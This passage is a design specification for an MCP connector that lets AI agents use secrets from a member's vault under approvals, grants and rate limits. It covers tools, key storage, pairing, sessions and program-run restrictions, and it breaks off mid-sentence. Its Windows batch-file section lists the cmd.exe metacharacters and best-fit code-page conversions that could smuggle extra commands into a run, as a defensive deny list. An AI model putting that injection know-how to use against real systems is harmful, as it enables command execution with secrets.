`vettid-agent mcp`: loads the state (protector), takes the lock (or
exits with "in use by another agent app"), collects what arrived while
it was not running, then collects by long poll, dispatches responses by
`re` to waiting tool calls, handles events (`device.session.granted`,
`.ended`, `approval.waiting`, `leash.grant.updated`, `relay.token.*`,
`identity.rotate`, `device.unlinked`), saves the state before
acknowledging a batch, and refreshes status statements. It writes only
MCP messages to standard output and logs to standard error. `pair`,
`status` and `forget` are run by the operator in a terminal and take the
same lock (`status` while a client runs says so and shows what the state
file holds).

## 4. Connector-specific matters

### 4.1 The MCP tools (AG1, AG1a, AG5)

Names follow LEASH §3.3 where it has one; VAULT-MESSAGING §10.11 gives
the mapping. Every tool returns MCP tool errors with a stable `code`
(the vault's error code, or the connector's own: `not_paired`,
`access_requested`, `access_denied`, `vault_unreachable`,
`owner_check_required`, `suspended`, `rate_limited_local`,
`superseded`: another copy of the request under the same request id
took its place, so its answer cannot be returned here, AG9; and
(0.1.15, vettid-agent #48) `withheld`: the vault's answer with the
value was lost twice, §4.4). With AG13
the vault adds `way_not_allowed` (body `{ways}`) and
`program_not_allowed`, and the connector `program_not_found`,
`run_failed`, `proxy_limit`, `proxy_not_found` and (0.1.15, vettid-agent
#42) `argument_not_allowed` (§4.9). With
VAULT-MESSAGING 0.85.3 the vault adds `env_not_allowed` (body
`{names}`), which the connector also returns itself before sending
once A3.8b wires runs (§4.9), and the connector `vault_too_old` (§4.5). (0.1.16, AG14) The connector also returns `separate_account_required` for a run or a proxy without the service (§4.9). (0.1.17) The stub returns `service_not_running` (no service) and `versions_differ` (the service and the stub are different versions) for every tool (A3.10a, §11). With VAULT-MESSAGING 0.93.0 the vault adds `cwd_not_allowed` (body `{where, path}`: an `item.run` whose `cwd`, an input file or its output folder is outside the item's `folders`); the connector also returns it, with the same text, when the folder is in the binding but not shared on this computer (`vettid-agent share`) or its real location is outside the shared folder (§4.9; not built); it is the working folder only, since files in and out need no share. It uses two texts, one for a working folder and one for `where: input` or `output` (§11). (0.1.17) A connector whose catalog entry for the item has no `folders` (a vault before VAULT-MESSAGING 0.93.0) answers `vault_too_old` for a run with `inputs`, `output` or a `cwd` outside `work/` (§4.9, §11). (0.1.17) The stub also returns `config_refused` when the pipe's configuration folder or file fails its checks (A3.10a, §11; 0.1.57: withdrawn, never built; `service_not_running` or `not_allowed` instead), and `member_is_admin` for every tool when the service refuses a member whose token holds Administrators (A5.5, §11; owner decision a, GC #15862).

| Tool | Vault request | Input | Result |
|---|---|---|---|
| `leash.list_available` | `agent.request{op: "catalog"}` | — | `{items: [{item_id, name, category, labels, ways, programs?, folders?, hosts?}]}` (never values, tags or rules; `ways` and the bindings since AG13; `folders` is `[{path, write}]`, 0.1.17) |
| `leash.request_secret` | `agent.request{op: "item.get"}` | `{item_id, fields?}` | the item, as text only (§4.9 "Reveal"), or `{status: "pending", request_id}` (AG9); only for an item whose ways include `reveal` |
| `leash.run_with_secret` (AG13) | `agent.request{op: "item.run"}`, then the run (§4.9) | `{item_id, field_id, argv, cwd?, how: "env" \| "stdin" \| "file", name?, env?, timeout_seconds?, inputs?, output?}` ((0.1.17, not built) `inputs`: `[{path, size}]`, `output`: `{folder, names}`; VAULT-MESSAGING 0.93.0 §10.11) | `{exit_code, signal?, timed_out, stdout, stderr, truncated, redacted, outputs?}`, or pending; (0.1.17, not built) `outputs: [{name, size, copied, redacted, reason?}]` for each named output; when `copied` is false, `reason` is one of `size` (over a cap), `link` (a link, reparse point or link count over 1), `owner` (not the slot's runner's file), `binding` (the binding no longer allowed the copy) or `missing` (§4.9) |
| `leash.git_transfer` (0.1.47, draft; (0.1.49) built and off, listed only once transfers are on) | `agent.request{op: "item.run"}` with `git` (VAULT-MESSAGING 0.101.0 "Git transfers"), then the transfer (§4.9 "Git transfers") | `{item_id, field_id, op: "fetch" \| "push", url, branch, id?, have?, bundle?, timeout_seconds?}`: `id` and `bundle` (an absolute path) for a push only, `have` (0–16, each commit once) for a fetch only; `id` and `have` stay with the connector, the vault gets `{op, url, branch}`; `timeout_seconds` default and most 600 | `{op, ok, pushed?, up_to_date?, tip?, bundle?, error?, reason?}`: `pushed` the commit the server acknowledged, `tip` the branch's tip once a fetch has it (§4.9), `reason` the interruption beside `maybe_pushed`, and (0.1.49) a short text beside every other `error`, `bundle` the path of the fetched bundle, `error` one of `not_fast_forward`, `rejected`, `maybe_pushed`, `not_found`, `too_large`, `bad_bundle`, (0.1.49) `bundle_not_sent` (push) and `bundle_missing` (fetch), `refused_objects`, `auth_failed`, `unreachable`, `timed_out`, `git_not_protected`; or pending |
| `leash.open_proxy` (AG13) | `agent.request{op: "item.proxy"}` (always referred) | `{item_id, field_id, host, seconds?}` | `{base_url, host, expires_at}`, or pending |
| `leash.close_proxy` (AG13) | — | `{base_url}` | `{}`; `proxy_not_found` |
| `leash.execute_action` | `agent.request{op: "item.use", action: "hmac-sha256"}` | `{item_id, field_id, data}` (`data` as text, or base64 with `data_encoding: "base64"`; 1–16,384 bytes) | `{result}` (base64 HMAC-SHA-256), or pending |
| `leash.check_status` | (the held request's response, §6.8) | `{request_id}` | `pending`, the result, or the error |
| `leash.connection_info` | `vault.status`, `leash.grant.list` (cached) | — | paired vault id, last contact, access session and its expiry, grants (scope, approval, limits, expiry, connections), `suspended` |
| v1.1: `vettid.connections.list`, `.get`, `vettid.messages.send`, `.list`, `.get`, `.read`, `vettid.profile.get`, `vettid.actions.list`, `.invoke` | the delegable owner types (§10.11) | as §10.4, §10.5, §10.8, §10.14 | as there; a message's attachment is never shown (§10.5.1 "Agents") |

Tool descriptions say plainly that values come from the member's vault
and give AG13's order: `leash.execute_action` where it suffices (the
value never enters the agent's context), then `leash.run_with_secret`,
then `leash.open_proxy`, and `leash.request_secret` last. The local rate limit (a token
bucket, 120 burst, 2 per second, per process) answers
`rate_limited_local` before anything reaches the vault. After a
`forbidden`, the connector does not retry on its own; the vault's
cooldowns (§10.11) make repeated refusals slower and can suspend the
connector.

### 4.2 Keys at rest (AG3)

- **What is secret**: the client's state (`client.State`: `ik_seed`,
  `kem_seed`, `relay_seed`, the vault record with tokens and the session
  keyring). Ed25519 and X-Wing keys cannot live in a TPM, the Secure
  Enclave or DPAPI as non-exportable keys, so the seeds are software
  keys wrapped by a key that the platform protects.
- **Format** (`internal/state`, vectors in `statefile.json`): a small
  JSON header `{v: 1, protector, wrapped_key, nonce, created_at}`,
  then XChaCha20-Poly1305 of the state under the data key with the
  header bytes as associated data. Written to a temporary file in the
  same directory, synced, renamed. A new data key at each pairing.
- **Owner-only**: directory 0700 and file 0600 on POSIX, checked on load
  (refuse a group- or world-readable state); on Windows the DACL of PR
  #4's design, checked on load.
- **Why not the old platform key.** It was an HMAC over attributes any
  local process can read (and the MAC address is visible on the local
  network), so it added obscurity, not a secret; it broke on hardware
  changes (hence `rebind`) and failed on Windows. A TPM-sealed key,
  a this-device-only Keychain item or DPAPI give what LEASH §3.4 asks
  ("Copying credentials to another machine MUST render them
  undecryptable") with keys the attacker cannot recompute.
- **Headless.** The passphrase protector (Argon2id, at least the
  vault's parameters for passwords, VAULT-MESSAGING §4.1; the strength
  rules of §1) is portable by nature: the file and the passphrase open
  it anywhere. `vettid-agent status` says "not bound to this computer"
  for it, and the plan records that this mode does not meet LEASH
  §3.4's platform binding.
  (Owner decision, 2026-10-17.) A passphrase file, or a regular file
  given by descriptor, must be owner-only on every platform: mode 0600
  or 0400 and owned by the operator on POSIX, and on Windows the same
  owner-only DACL check as the state file.
- **Windows: domain accounts and roaming profiles** (owner decision,
  2026-10-18). User-scope DPAPI binds the keys to this computer only for
  a local or Microsoft account without a roaming profile. For a domain
  account the organization can recover the keys; with a roaming profile
  they open wherever the profile is loaded. The connector does not
  refuse either: `pair` (when it chooses DPAPI) and `status` show a
  notice (§11). A domain account: the computer is joined to an Active
  Directory domain and the user's account domain is not the computer's
  name. A roaming profile: `GetProfileType` says roaming, or the user's
  `ProfileList` entry has a `CentralProfile`. A check that fails gives
  no notice (a debug log only), so no notice is not a guarantee.
- **macOS** (owner decision, 2026-10-18, option A). Only the data
  protection keychain is used: the item is
  `kSecAttrAccessibleWhenUnlockedThisDeviceOnly` and not
  synchronizable. That keychain needs a `keychain-access-groups`
  entitlement authorised by a provisioning profile, so only the signed
  app bundle (`vettid-agent.app`, built in A5 with the owner's App ID
  and Developer ID provisioning profile) can use it. A bare or unsigned
  binary gets `errSecMissingEntitlement`; the connector then uses the
  passphrase protector and says why. The file-based login keychain is
  not used: it silently drops `ThisDeviceOnly`, its items travel with
  Time Machine and Migration Assistant, and its access list makes a
  rebuilt binary hang on a prompt.
- **In the separate-account mode** (0.1.16, AG14; AGENT-SEPARATE-ACCOUNT
  §3 "Keys at rest"; nothing built). The state is under the connector's
  account, in a folder only that account can open (`%ProgramData%\VettID\agent\<n>\`,
  `/var/lib/vettid-agent/<n>/`, `/Library/Application Support/VettID/agent/<n>/`).
  - **Windows:** DPAPI of the connector's virtual service account. Its
    master key is protected by LSA secrets, so any SYSTEM process can
    decrypt it. The roaming-profile and domain-account notices above no
    longer apply. The runners' random passwords are kept under the same
    DPAPI. The connector's account is always the virtual service
    account (0.1.19, the owner's decision, GC #15936; the CI probe of
    vettid/vettid-agent#53 showed DPAPI needs no privilege beyond
    `SeChangeNotifyPrivilege`; 0.1.26: it also holds
    `SeAssignPrimaryTokenPrivilege`, for runs, A3.10b).
  - **Linux:** `LoadCredentialEncrypted=` sealed to the TPM 2.0
    (systemd-creds), preferred over putting the service user in the
    `tss` group; never a passphrase typed at start (a service cannot
    prompt). The TPM-or-passphrase rule of AG3 is for the same-account
    connector. **A key-handling change, said plainly** (a security path,
    §9 rule 6): the elevated `pair` generates the data key and seals it
    as the systemd credential, where today the connector does (a new
    data key at each pairing; any later rotation also goes through an
    elevated command). It gets its own independent review before code,
    as A5.4 says for macOS. A machine without a TPM 2.0 (owner c, GC #15786):
    `install` stops with a clear message unless `--no-tpm` is given. With
    `--no-tpm` the credential is sealed to systemd's host key, which
    root can read and which is not bound to hardware; `install` says so
    in its output and `status` shows it. (The lead's call) `--no-tpm` on a
    machine that has a TPM 2.0 is refused with a clear message (§11).
  - **macOS:** the System keychain with an access list naming the
    connector, created by the elevated `pair`, as in A5.4 (the data
    protection keychain needs a logged-in user, which a daemon never
    has), subject to A5.4's keychain check (note §3: it may not work
    for a daemon that is not root). Runs and proxies wait for signed
    builds (Q4 c).
  - `forget` is an elevated command in this mode (§4.7).
  - **Wipe in the separate-account mode** (0.1.16). The service cannot
    delete its own sealed credential (Linux) or keychain item (macOS):
    the elevated `forget` does. On `device.unlinked` (AG12) the service
    deletes the state file it owns, stops using the credential or item
    and marks the pairing gone; the sealed credential or item stays
    until an elevated `forget` removes it, and `status` says so. On
    Windows DPAPI keeps no key outside the file, so the state file's
    deletion is the wipe. The elevated commands are listed in §4.7.
- **Wipe** (`forget`, `device.unlinked`): overwrite and delete the state
  file, delete the protector's key (the Keychain item; the TPM and
  DPAPI protectors keep none outside the file), drop the
  in-memory device. A behavior change here is a §9 rule 6 path.
  (Owner decision, 2026-10-17.) The TPM protector keeps no object on
  the TPM: the sealed object lives only in the state file. So after
  `forget`, an old copy of the state file recovered from the disk (a
  backup, a snapshot, an SSD's remapped blocks) can still be opened on
  the same computer until its TPM is cleared. Opening such a copy needs
  the copy (from a backup, a snapshot or the raw disk) and access to
  that computer's TPM; DPAPI behaves the same way. Accepted for v1, and said in the README.

### 4.3 Pairing (§6.7)

1. The member opens Devices & agents on the phone and chooses "Pair an
   agent" (§7.2); the app sends `device.pair.create{role: "agent"}` and
   shows the QR and the code (the bare payload; pairing links stay bare,
   §6.4). A connector runs on a computer without a camera as a rule, so
   the member copies the code to it; the SAS comparison is what makes
   that safe (§6.4 "accepting with it is caught by the SAS comparison").
   (0.1.22) The app now sends `form: "code"` and shows an 8-character
   pairing code, `XXXX-XXXX`, which the member types into the
   connector (VAULT-MESSAGING §6.7.2). The link stays as the app's
   fallback ("Show a link instead"), and the connector takes both.
2. `vettid-agent pair` reads the code (argument, prompt or standard
   input; never logged), checks `t = "a"`, the hash and the expiry
   (§6.4), creates fresh keys (`client.New`, role `agent`, the AG11
   name), sends `hs.init`, and prints the six-digit SAS.
   (0.1.22) **A short code.** The input is parsed in VAULT-MESSAGING
   §6.7.2's order: spaces and hyphens removed; 8 characters left is a
   code, upper-cased and refused at once if any character is outside
   the alphabet, with nothing sent; anything else is parsed as a link.
   The connector uses its environment's relay, or `--relay <url>` when
   the phone showed a relay under the code; it normalizes that to the
   canonical form (`https://`, lower-case host, `:port` only when not
   443, no path or trailing slash, a DNS name in lower-case ASCII or
   punycode, never an IP literal; a bare host or `host:port`, as the
   phone shows it, gets `https://`) and refuses anything else. It reads
   the relay's salts and checks them as §6.7.2 says (at most 2,
   recomputed from epoch and nonce, epochs within their windows by its
   own clock with 120 s of skew); a list refused for the clock check
   ends with the clock text, any other refusal with "That code didn't
   work", and nothing is redeemed. It computes a tag for each
   salt (Argon2id, 256 MiB, purpose `a`, `pw` passed as bytes and a
   length); if the first derivation cannot get its memory, it stops
   there with the memory text, before redeeming, and the code is not
   spent. It redeems **once**, never retrying on its own. A `404
   code_unknown` ends with "That code didn't work". A `429`, a `5xx`
   or a network error ends with the relay text; the member may run
   `pair` again by hand. On `200` it derives the key with the claim's
   salt, opens the blob with the associated data of §6.7.2, checks the
   bundle as for a link (`kind` `agent`, `remote` false, `exp`), and
   goes on from `hs.init` as above. Any failure after the redeem drops
   everything and gives the "didn't work" text; nothing falls back to
   another way of reading the claim. The code, the tags and the derived
   keys are never logged or saved; the state file records only what it
   records for a link.
3. It waits for `device.paired` or `device.pair.rejected` until 10
   minutes after its `hs.init` (0.10.4, 0.10.5), saving the state after
   each step. On `device.paired` it records the device id and, if
   `session_expires_at` is present, the first access session; it then
   asks for its grants (`leash.grant.list`). A re-pairing always uses
   new keys (a re-paired device's old relay key stays denylisted, §6.7).
4. **Its own session after a start.** No message returns an agent's
   current access session today (`vault.status` has only a device
   count; `device.list` is for apps and desktops), so at start the
   connector probes with `leash.grant.list` (`session_required` means
   none). Decided by the owner (2026-10-18; VAULT-MESSAGING 0.41.0):
   `vault.status` returns the calling device's own `session` (AV8). The
   probe stays until the vault ships it; then the connector reads
   `session` from the `vault.status` it already sends at start.

### 4.4 Access sessions and approvals (§6.8)

- Without a session the vault answers the connector's requests
  `session_required` or `forbidden` and drops other messages; only
  `vault.status`, `device.session.request`, `device.session.end` and the
  transport types pass. The connector checks its known session expiry
  before sending, and asks per AG8.
- A grant replaces the current session, so a request within a session
  renews it; the connector renews on request only, never silently.
- Referred and held requests: `approval.waiting{approval_id,
  request_id, exp}` makes the connector wait until `exp` (+ 30 s) for
  the response instead of the usual 30 s (§8.1); a retransmission reuses
  the inner `id` (at most twice, §8.6), and the vault's dedupe answers
  it. (0.1.13) For `item.get`, `item.run` and `item.proxy` the dedupe's
  answer is a copy without the secret value (VAULT-MESSAGING 0.91.1
  §8.2): a run or proxy answer without `value`, or an `item.get`
  answer with a field without `value`, means "ask again as a new
  request". (0.1.14) Every such copy carries `withheld: true`
  (VAULT-MESSAGING 0.92.0, owner decision a, GC #15273; vault card GC
  #15279), which the connector checks first; the missing `value` stays
  as a backstop. (0.1.15) As built in vettid-agent #48:
  - The marker is checked first, for every op, before anything else in
    the answer is read, so stale values a copy may still carry never
    reach the result or the log. `withheld` with any other value
    (`false`, `null`, a string, a number) is `protocol_error`: a live
    answer never carries the member.
  - The backstop is `item.get`'s: a field without `value` means a copy.
    A `null` `value` is no longer read as "no stored value"; it is
    `protocol_error`.
  - The connector asks again **once** (`AskAgain = 1`; chosen, not in
    the spec, since each new request may prompt the member again), as a
    new request under a new inner id. The tool's `request_id` stays, so
    `leash.check_status` keeps working; `approval.waiting` naming the
    old inner id is ignored. Asking again renews no access session.
  - A second copy ends the request with `withheld` (§11 "Answer lost").
    A refusal of the new request is the outcome; the agent never gets
    an empty item (except the notes-only case below).
  - Nothing is asked again when the tool call ended without its
    `request_id` (nobody waits for it), when the agent is suspended
    (`suspended`) or when the vault is known held
    (`owner_check_required`).
  - A notes-only item's copy from a vault without the marker is not
    caught (it arrives as an item without fields); the vault side
    (vettid-vault #285) ships first or together.
  - `item.run` and `item.proxy`: the marker check sits before the op
    switch, so it will apply once A3.8b and A3.9 add those ops; their
    "without `value` starts nothing" backstop is built with them.
- **Held vault** (§3.6.3): `owner_check_required` for everything but
  `vault.status` and `device.session.end`; status statements lapse within
  `status_ttl`. The connector reports "Your vault is waiting for your
  daily check" and does not retry until a successful `vault.status`
  shows the vault is not held. (Owner decision, 2026-10-18.) Neither
  `leash.grant.updated` nor `device.session.granted` ends the hold:
  events arrive in no order (VAULT-MESSAGING §8.4), so one sent before
  the hold can arrive after it. While held, the connector sends
  `vault.status` again at most once a minute, from tool calls.
- **Locked vault** (§12.1): requests wait in the vault's mailbox and get
  no answer, and statements lapse. (0.1.24) A locked vault sends nothing
  at all, and neither it nor the relay says that it is locked, so the
  connector goes by silence. A request with no sign from the vault by
  the tool's 20 s wait (no answer, no `approval.waiting`, and nothing
  else from the vault since the tool call began, its access check
  included) answers `vault_unreachable`
  with the §11 text "Vault locked or unreachable" and its `request_id`,
  still in flight (AG9): the first call and `leash.check_status` answer
  alike, and a late answer is still collected. A request the vault
  holds for approval, or one sent while the vault sends anything else,
  stays `pending`. Such a silence also makes the access session unknown
  until a `vault.status` answers, as after a resume, and so does a
  request whose copies (§8.6) run out with nothing from the vault since
  the last one was sent, even if the vault was heard from earlier in it:
  `leash.connection_info` shows `unknown`, with no expiry and
  `grants_confirmed` false, and the next tool call that makes a request
  to the vault sends `vault.status` first, which asks nothing of the
  phone. Contact is judged when a message arrives, so mail the vault
  sent before it locked, arriving late, counts as contact.

### 4.5 Grants and status statements (§10.11)

The connector keeps its grants from `leash.grant.updated` and
`leash.grant.list` (fetched at every session start: the vault sends
`leash.grant.updated` only within a session, and initial grants reach
the connector at pairing only when the approval also granted a session).
It never presents a delegation that is not among its current grants, and
presents none while `suspended` is true (chosen; not in the spec:
the vault issues no statements then anyway). Status statements are
refreshed when less than a quarter of their lifetime (at least a minute)
remains, as `client.LeashPresent` does.

**Grant-set sequence numbers** (VAULT-MESSAGING 0.41.0 §10.11; vault
AV7, connector A3.5). Events and answers arrive in no order (§8.4), so
a `leash.grant.list` answer sent before a revocation could be applied
after it and bring the revoked grant back. Each `leash.grant.updated`
and each agent's `leash.grant.list` answer carries the `grant_seq` of
the set it describes. The connector keeps the highest `grant_seq` it
has seen, in the state file. It ignores a list or update with a lower
number. One with an equal number describes the same set: the connector
keeps its set and takes only fresher status statements from it (the
vault sends the same set again with fresh statements, for example when
a hold ends). A re-paired connector starts with new state, and the
vault's numbers for it start at the vault's current value, not 0.
The connector needs a vault that sends `grant_seq` (AV7; owner
decision of 2026-10-18: no fallback for older vaults): it ignores a
list or update without one, so A3.5 is released only after AV7 is on
staging.

The lead's rules for A3.5 (2026-11-05):

- **Higher, lower, equal.** A higher `grant_seq` replaces the set,
  whether it comes in a list or an update, so it can add grants as well
  as remove them. A lower one is ignored. An equal one keeps the set and
  takes only the newer status statements.
- **Marks learned outside the sets.** (0.1.13, as built in
  vettid-agent #43) Only a `leash.status.get` answer marks: `not_found`
  marks that grant dead, and `forbidden` marks the agent suspended, so
  nothing is presented. An `agent.request` answer `forbidden` names no
  grant: it marks nothing and asks for a fresh list at once (not
  waiting out the pause after failed lists, except for a vault known
  to be too old for `grant_seq`), whose number says whether the agent
  was suspended or a grant revoked. The connector keeps its counter
  `gen` for these marks only.
  A list answered before the revocation can carry a higher number than
  the connector's and would bring the grant back, so a mark is cleared
  only by the answer to a list this process sent after learning it,
  with a number at least the one kept. An equal or higher number alone
  never brings a dead grant back.
- **"Listed in this session".** An equal number counts as listed in
  this session only as the answer to this process's own list, never as
  an event.
- **Pairing.** The connector does not record the `grant_seq` of the
  `leash.grant.updated` in the `device.paired` batch: a number kept
  without its set would make a later list with the same number keep an
  empty set.
- **Without.** A `grant_seq` of 0, absent, or not an unsigned 64-bit
  integer counts as absent (VAULT-MESSAGING 0.85.3), and the list or
  update is ignored.
- **An old vault.** An ignored list counts as a failed list: the
  connector tries again after 15 s, doubling to 5 minutes, logs it once
  per session, and answers tools that need grants with `vault_too_old`
  and its text (§11; owner decision of 2026-11-05).
- **State.** The state file's header `Version` stays 1. Its `leash`
  member goes to `"v": 2` and holds `grant_seq`. A `"v": 1` member reads
  as "number unknown": only the answer to this process's own list
  widens it.

**Delegation checks** (owner decision, 2026-10-18; deliberate). Agents
never get the member's credential key. The connector checks a
delegation's signature under its own `iss`, and that its members match
the grant's, for internal consistency only; it does not decide whether
`iss` is the member's key. The vault enforces delegations; a relying
party checks `iss` against the key it trusts for the member
(VAULT-MESSAGING §10.11, verification step 1).

### 4.6 Offline, tokens and relay retention

The vault's standing token for the connector lasts at most 30 days and
the relay keeps messages 14 days (RELAY-PROTOCOL `message_ttl_seconds`
1,209,600). The vault re-mints tokens with under 10 days left at each
unlock and sends `relay.token.issued` (§7.2); the client also re-issues
its own token to the vault before it ends. A connector whose MCP client
runs it at least every two weeks never lapses: on start it collects what
waited at the relay. One that stays off longer can miss a re-issued
token (the relay keeps it 14 days), and after about a month can find
its token expired and the re-issued one gone from the relay; then it
re-pairs: the owner confirmed this as the recovery (§7.3 Q4,
VAULT-MESSAGING 0.40.0 §7.2).

(0.1.16, AG14; AGENT-SEPARATE-ACCOUNT §5.) In the separate-account mode
the service is started on demand (socket activation; on Windows, by the
stub) when a stub connects and catches up on start as above. After the
last stub leaves it reaches the vault only while a run is in flight
(0.1.40: on Windows, over the vault link that outlives the stub, §4.9) (a
referred run still waiting for approval counts) or a run's answer is
kept for `check_status` (10 minutes), then stops after its idle time
(§4.9). So "runs it at least every two weeks" means a stub connects at
least that often. After a resume or a jump in the clock the service
treats its access session as unknown until a `vault.status` answers
(§4.4); runs and proxies wait for that answer.

### 4.7 What the connector never does

Stores or logs an item value, an SAS or a pairing code; caches a
secret beyond the one tool result (a run keeps it in memory until its
process ends, a proxy until it closes, §4.9); retries a `forbidden`;
sends anything to a service other than the vault's relay (except a
proxy's requests to its item's bound host, and (0.1.49) once they are
switched on a git transfer's to the server the member approved, §4.9;
built in the connector, not yet in the vault, AV13); runs as root or
SYSTEM; listens on a network interface or a local socket (except a
proxy's listener on 127.0.0.1 while an approved proxy lasts, §4.9, and
(0.1.16, AG14) the local channel of the separate-account mode: on
Windows a named pipe whose access list gives only the member and the
service access (and, for `pair`, `forget` and `status` only, never for
tools, an elevated administrator at high integrity or above, or root;
the lead's call), on Linux and macOS a Unix socket made by the service
manager, with the peer's user id checked; AGENT-SEPARATE-ACCOUNT §4).
(0.1.16) "Runs as root or SYSTEM" is about the connector service and its
runs, which never do. Elevated by design in that mode: `install`,
`pair`, `forget`, the uninstaller and upgrades (and, on macOS, the
package's `postinstall`), which an administrator starts from the
administrator-only path (note §5), and the POSIX run helper, a small
root service that starts a program only as a runner account and never
as root (note §3). `share` is not built: it is card #15814 (A5.5a; 0.1.17)
(AG14), and until then runs use `work/` only. **(0.1.16, the lead's
call)** The service accepts `pair` and `forget` only from a client
whose token shows an elevated administrator (A3.10a, A3.10b).

### 4.8 The dev-stack harness (AG7)

- vettid-vault's `cmd/devstack` (README "Local dev stack for app
  development"): the real relay, LocalStack, the parent, the dev enclave
  with all optional features (`-features all`, `leash` included), the
  member API stand-in and the control port. One stack at a time; it
  refuses to start below `-wait-free-mem` (8 GB by default).
- **The member's app is `vaultctl`** (dev build, which the dev stack
  builds into its data directory): `vaultctl init -role app`, `api-enroll`
  with a fresh test GUID and PIN (as the dev stack enrolls its peer),
  `credential create` and `credential unlock` (grants need the unlock
  window), `device.pair.create{role: "agent"}`, `device.pair.approve`
  with `session_seconds` and `grants`, `share set -agent` for
  `items.read`, `approval.decide`, `leash revoke|resume`,
  `device.unlink`. The first step of A2.4 is to confirm this sequence on
  the dev stack; if a step is missing, it becomes a vettid-vault PR
  (AV5) and is reported in a vettid.org issue.
- **Relay origin**: tokens name `https://relay.vettid.test`; test builds
  of the connector map it to the dev stack's TLS front with the test
  root from `GET /dev/trust` (as `vaultctl` does with
  `VAULTCTL_DEV_RESOLVE`), through `client.Config.HTTP`. That code
  exists only under the `devstack` build tag, and a release check fails
  if it is linked into a release binary.
- **The separate-account mode** (0.1.16, AG14; AGENT-SEPARATE-ACCOUNT
  §10). The dev-stack tests of the service run it under test accounts
  made for the test (on Windows the pipe, DPAPI, run and cleanup
  tests listed in A3.10a to A3.10c and A5.5), never the implementing
  agent's own account.

### 4.9 Four ways to use a secret (AG13)

**Why.** `leash.request_secret` hands the value to the agent's app.
Many MCP clients keep every tool answer in their chat history or in
logs on disk, so the value may stay there indefinitely; and an answer
that follows MCP's advice to send both `structuredContent` and a text
form carries the value twice. So the connector offers four ways, best
first, and the agent uses the best one the item allows for its task
(VAULT-MESSAGING 0.42.0 §10.11 "Ways to use a secret"):

| # | Way | Tool | The value reaches |
|---|---|---|---|
| 1 | Use without seeing | `leash.execute_action` (`item.use`) | the vault only |
| 2 | Run a command with the secret | `leash.run_with_secret` (`item.run`) | the connector and the one process it starts |
| 3 | Local proxy for an API key | `leash.open_proxy` (`item.proxy`) | the connector and the item's bound host |
| 4 | Reveal | `leash.request_secret` (`item.get`) | the agent and its app |

The member allows, per agent and item, a set of ways (`use` always);
`leash.list_available` shows each item's `ways`, its allowed `programs`
and its `hosts`. The connector does not pick a way for the agent; a
request the item does not allow is answered `way_not_allowed` with the
allowed ways, so the agent can choose again.

**Run** (`leash.run_with_secret`; vault `item.run`).

- **The command.** `argv` is 1–64 strings (each at most 4,096 bytes,
  32,768 in all). No shell is involved unless `argv[0]` is one: the
  connector starts the program directly. `argv[0]` is an absolute path
  (an existing regular file, executable by the operator) or a bare name,
  which the connector looks up on its fixed search path only: on POSIX
  `/usr/local/bin:/usr/bin:/bin` (on macOS also `/opt/homebrew/bin`),
  on Windows `%SystemRoot%\System32;%SystemRoot%`, plus the directories
  the operator adds with `--run-path`. Never the agent's or the
  inherited `PATH`, which may name directories the agent can write. A
  relative path with a separator is refused (`program_not_found`); on
  Windows `/`, `\` and a volume name (`C:`) each count as one (the
  lead's answer, 2026-11-05). Symbolic links are resolved; the result
  is the `program` the vault checks against the item's `programs` and
  the phone shows. (0.1.13) The vault refuses a `program` with a `~`
  in its last element (`bad_request`, VAULT-MESSAGING 0.91.1: on Windows
  an 8.3 short name), and flags launchers and evaluators `shell`, so
  they are always referred; it compares names without `.exe`, `.com`,
  `.cmd`, `.bat` or `.ps1` endings for that flag. A run answer with
  `withheld: true` (0.1.14) or without `value` (the vault's cached
  copy, VAULT-MESSAGING §8.2) starts nothing; the connector asks again
  as a new request (§4.4; the marker check is built, vettid-agent #48,
  and applies once A3.8b adds runs, with the missing-`value` backstop).
- **What is refused as a program** (2026-11-05; the owner's decisions
  and the lead's design notes): on Windows a program without one of
  the extensions `.exe`, `.com`, `.cmd` or `.bat` (a bare name is
  looked up as `.exe`, then `.com`, only; a batch file is found only
  when named with its extension),
  a UNC path, a stream name (`file:stream`), a drive that is not a
  fixed local NTFS or ReFS drive (owner decision 2026-11-05; NTFS only
  for a batch file, below), and a junction or
  other reparse point anywhere in the resolved path (also caught at the
  hold: the held file's final name must equal the resolved path); on every platform,
  a path that is not a regular file the operator may run, and a script
  (`#!`, below, (owner decision 2026-11-05)). Each is `program_not_found`, with the
  reason in the log.
- **Windows batch files** (`.cmd`, `.bat`; owner decision b, GC #14880;
  as built in vettid-agent #42). `cmd.exe` parses a batch file's
  arguments again, so a batch run is allowed only with every value it
  sees checked, fail closed (`argument_not_allowed`, §11):
  - **Refused in an argument, the value of a variable the request
    sets, and the secret when given in a variable:** any of `% & | < > ^ ( ) ! "`, a control
    character (below U+0020, and DEL), and any character outside ASCII.
    Why: `%` expands even inside quotes; `& | < >` run or redirect once
    `%~1` strips the quotes; `( )` end a block early; `^` is dropped by
    `%~1`; `!` expands under delayed expansion; `"` cannot be escaped;
    a line break ends the command; a non-ASCII character can be
    converted by best fit to `"` or `\` (U+FF02, `¥`).
  - **The batch file's path, its working folder and the account
    variables it is given** (vettid-agent #51; owner decisions b, a and a,
    GC #15715, #15728, #15742; measured on Windows 11, GC #15712):
    `cmd.exe` passes non-ASCII unchanged, and the risk is a child that
    reads its command line in the ANSI code page, where Windows' best fit
    turns some characters into metacharacters. So these may hold
    non-ASCII characters, but the ASCII refused set and control
    characters stay refused, and so does any non-ASCII character that
    `WideCharToMultiByte` with the system's code page (`GetACP`, read at
    each run; best fit on) turns into a byte in the refused set, a `\`,
    `/` or `:`, a control byte or DEL, a DBCS second byte included (on
    cp932, for example, タ ends in `^`); a character that becomes `?` is
    allowed, and a failed conversion, or bytes that aren't UTF-8, refuse. A path such as
    `C:\Program Files (x86)\…` still cannot hold a batch file that runs
    with a secret.
    - The account variables are those copied from the connector's
      own environment, `USERPROFILE`, `USERNAME`, `HOMEDRIVE`,
      `HOMEPATH`, `APPDATA` and `LOCALAPPDATA` (which neither the request
      nor `--run-env` can set). They also may not end in a backslash,
      except exactly `HOMEPATH=\` (a mapped home drive's root, GC
      #15742; a batch file that quotes `"%HOMEDRIVE%%HOMEPATH%"` then
      hands a C-runtime child `"H:\"`, an accepted residual).
    - `PATH`, `TEMP` and `TMP`, which the connector sets, get only the
      code-page check and may not end in a backslash: the ASCII part
      would refuse a `--run-path` under `C:\Program Files (x86)`. A
      drive's or share's root is refused as a `--run-path`
      (`CheckRunPaths`; the flag itself comes with A3.8b).
    - The check relies on the connector having no UTF-8
      `activeCodePage` manifest (`GetACP` would then report 65001); a
      test fails and the release-binary check refuses if one appears.
  - **Also refused:** an argument or variable value that ends in a
